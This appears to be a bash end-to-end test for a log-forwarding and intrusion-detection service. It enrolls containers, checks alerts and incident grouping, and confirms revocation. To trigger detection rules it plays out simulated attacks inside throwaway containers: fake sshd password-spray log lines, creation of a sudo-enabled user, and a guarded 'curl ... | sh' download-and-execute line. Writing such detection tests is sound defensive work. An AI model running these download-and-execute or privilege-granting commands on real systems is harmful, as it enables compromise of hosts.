#!/usr/bin/env bash
# End to end: enroll a container with the real install command, let its rsyslog
# forward over mutual TLS to the receiver, check the receiver accepted it, then
# revoke the server and check the receiver turns it away.
#
#   DOCKER="sudo docker" scripts/test-receiver-e2e.sh [image ...]
set -euo pipefail

DOCKER=${DOCKER:-docker}
BASE_FILES=${BASE_FILES:-"-f deploy/docker-compose.yml"}
COMPOSE="$DOCKER compose $BASE_FILES -f deploy/docker-compose.e2e.yml"
NETWORK=${NETWORK:-deploy_default}
IMAGES=${*:-"debian:12 ubuntu:24.04"}
TENANT=rx-$(date +%s)

$COMPOSE up -d --build --wait >/dev/null
cli() { $COMPOSE exec -T api python -m app.cli "$@"; }
since=$(date -u +%Y-%m-%dT%H:%M:%SZ)
cli tenant create --name "Receiver E2E" --slug "$TENANT" >/dev/null

fail=0
for image in $IMAGES; do
  name="rx-$(echo "$image" | tr ':.' '--')"
  echo "=== $image"
  cli server add --tenant "$TENANT" --name "$name" >/dev/null
  cmd=$(cli server enroll --tenant "$TENANT" --name "$name" | grep '^f=\$(mktemp)')
  cid=$($DOCKER run -d --network "$NETWORK" -e CMD="$cmd" "$image" sleep infinity)
  $DOCKER exec "$cid" bash -ec '
    export DEBIAN_FRONTEND=noninteractive
    apt-get update -qq && apt-get install -y -qq curl sudo >/dev/null
    sh -c "$CMD" >/dev/null
    sed -i "/imklog/s/^/#/" /etc/rsyslog.conf
    rsyslogd
    sleep 2
    logger -p auth.info -t bastion-e2e "hello from $(hostname) before revoke"'
  server_id=$($DOCKER exec "$cid" sed -n 's/^server_id=//p' /etc/bastion/enrollment.conf)

  ok=0
  for _ in $(seq 1 20); do
    if $COMPOSE logs --since "$since" receiver 2>/dev/null | grep '"receiver stats"' | tail -1 \
        | grep -q "\"$server_id\": [1-9]"; then ok=1; break; fi
    sleep 1
  done
  if [ $ok -eq 1 ]; then echo "accepted: messages from $server_id arrived"; else echo "FAIL: nothing accepted from $server_id"; fail=1; fi
  # Stored in raw_events and reflected in server health (WP-07).
  health=$(cli server health --tenant "$TENANT" | awk -F'\t' -v n="$name" '$1==n')
  echo "health: $health"
  if echo "$health" | awk -F'\t' '{exit !($3 != "never" && $4 > 0)}'; then
    echo "stored: raw events and last-seen recorded"
  else
    echo "FAIL: nothing stored for $name"; fail=1
  fi
  # Normalized by the worker into events (WP-08).
  normalized=0
  for _ in $(seq 1 30); do
    n=$(cli ingest events --tenant "$TENANT" --limit 500 | awk -F'\t' -v n="$name" '$2==n' | wc -l)
    if [ "$n" -gt 0 ]; then normalized=1; break; fi
    sleep 1
  done
  if [ $normalized -eq 1 ]; then
    echo "normalized: $n events, e.g. $(cli ingest events --tenant "$TENANT" --limit 500 \
      | awk -F'\t' -v n="$name" '$2==n {print $3}' | sort | uniq -c | sort -rn | head -3 | xargs)"
  else
    echo "FAIL: no normalized events for $name"; fail=1
  fi

  # rsyslog's own "exiting on signal" line is emitted during shutdown and is not
  # forwarded reliably (no systemd in these containers), so send the same text
  # through the real forwarding path: event -> normalized -> R10 alert (WP-12).
  $DOCKER exec "$cid" logger -p syslog.info -t rsyslogd '[origin software="rsyslogd"] exiting on signal 15.'
  alerted=0
  for _ in $(seq 1 60); do
    if cli alerts list --tenant "$TENANT" --limit 50 | awk -F'\t' '$3=="R10"' | grep -q "rsyslog stopped"; then
      alerted=1; break
    fi
    sleep 1
  done
  if [ $alerted -eq 1 ]; then echo "detected: R10 alert for stopped rsyslog"; else echo "FAIL: no R10 alert"; fail=1; fi

  # A password spray that ends in a login, in sshd's format (WP-10): R01 + R02.
  $DOCKER exec "$cid" sh -c '
    for u in admin oracle test ubuntu pi; do
      logger -p auth.info -t sshd "Failed password for invalid user $u from 203.0.113.66 port 4242 ssh2"
    done
    logger -p auth.info -t sshd "Accepted password for deploy from 203.0.113.66 port 4243 ssh2"'
  # Real account tools (WP-11): new user (R05), added to sudo (R06).
  $DOCKER exec "$cid" sh -c 'useradd -m e2e-mallory && gpasswd -a e2e-mallory sudo >/dev/null'
  # A download-and-execute through real sudo (WP-12, R12). "true ||" means nothing is fetched.
  $DOCKER exec "$cid" sudo sh -c 'true || curl -s http://127.0.0.1:9/e2e-dl | sh'
  for rule in R01 R02 R05 R06 R12; do
    found=0
    for _ in $(seq 1 60); do
      if cli alerts list --tenant "$TENANT" --limit 50 | awk -F'\t' -v r="$rule" '$3==r' | grep -qE '203.0.113.66|e2e-mallory|e2e-dl'; then
        found=1; break
      fi
      sleep 1
    done
    if [ $found -eq 1 ]; then echo "detected: $rule"; else echo "FAIL: no $rule alert"; fail=1; fi
  done
  # The alerts above are one attack: grouped into one escalated incident (WP-13).
  grouped=0
  for _ in $(seq 1 60); do
    if cli incidents list --tenant "$TENANT" --limit 20 | awk -F'\t' '$3=="critical"' \
        | grep -q 'Possible compromise of'; then
      grouped=1; break
    fi
    sleep 1
  done
  if [ $grouped -eq 1 ]; then
    echo "grouped: $(cli incidents list --tenant "$TENANT" --limit 1 | tail -1 | cut -f3,5,6 | tr '\t' ' ')"
  else
    echo "FAIL: no critical incident"; fail=1
  fi

  cli server revoke --tenant "$TENANT" --name "$name" --reason "receiver e2e" >/dev/null
  sleep 3  # > identity cache and recheck interval
  $DOCKER exec "$cid" logger -p auth.info -t bastion-e2e "after revoke"
  $DOCKER exec "$cid" sh -c 'kill -HUP $(cat /run/rsyslogd.pid) 2>/dev/null || true'
  rejected=0
  for _ in $(seq 1 30); do
    if $COMPOSE logs --since "$since" receiver 2>/dev/null \
        | grep -E '"kind": "(unknown_or_revoked|revoked_during_connection)"' | grep -q .; then
      rejected=1; break
    fi
    $DOCKER exec "$cid" logger -p auth.info -t bastion-e2e "after revoke (retry)"
    sleep 1
  done
  if [ $rejected -eq 1 ]; then echo "rejected: revoked server turned away"; else echo "FAIL: revoked server not rejected"; fail=1; fi
  $DOCKER rm -f "$cid" >/dev/null
  since=$(date -u +%Y-%m-%dT%H:%M:%SZ)
done
exit $fail
